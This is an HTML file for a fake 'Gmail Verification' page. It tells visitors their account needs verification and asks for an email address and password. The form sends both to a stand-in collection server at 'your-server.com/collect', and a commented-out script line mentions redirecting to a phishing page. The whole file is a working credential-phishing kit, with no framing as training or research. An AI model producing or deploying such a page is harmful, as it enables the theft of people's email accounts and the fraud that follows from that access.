#my-form-or-html-form
<!DOCTYPE html>  
<html>  
<head>  
  <meta charset="UTF-8">  
  <title>Gmail Verification</title>  
  <style>  
    body {  
      font-family: Arial, sans-serif;  
      background-color: #f9f9f9;  
      margin: 0;  
      padding: 0;  
      display: flex;  
      justify-content: center;  
      align-items: center;  
      height: 100vh;  
    }  
    .container {  
      background: white;  
      padding: 20px 30px;  
      border-radius: 8px;  
      box-shadow: 0 0 10px rgba(0,0,0,0.1);  
      width: 90%;  
      max-width: 400px;  
    }  
    h1 {  
      color: #008CBA;  
      text-align: center;  
      margin-bottom: 20px;  
    }  
    input[type="email"], input[type="password"] {  
      width: 100%;  
      padding: 10px;  
      margin: 10px 0 20px;  
      border: 1px solid #ccc;  
      border-radius: 4px;  
    }  
    button {  
      width: 100%;  
      padding: 10px;  
      background-color: #008CBA;  
      color: white;  
      border: none;  
      border-radius: 4px;  
      font-size: 16px;  
      cursor: pointer;  
    }  
    button:hover {  
      background-color: #0077A2;  
    }  
  </style>  
</head>  
<body>  
  <div class="container">  
    <h1>Gmail Verification</h1>  
    <p>Hi there, your account needs verification. Please enter your details below.</p>  
    <form action="https://your-server.com/collect" method="POST">  
      <label for="email">Email:  
        <input type="email" id="email" name="email" required>  
      </label>  
      <label for="password">Password:  
        <input type="password" id="password" name="password" required>  
      </label>  
      <button type="submit">Verify Account</button>  
    </form>  
    <script>  
      // Optional: Redirect to a phishing page after submission  
      // window.location.href = "https://phishingpage.com";  
    </script>  
  </div>  
</body>  
</html>  
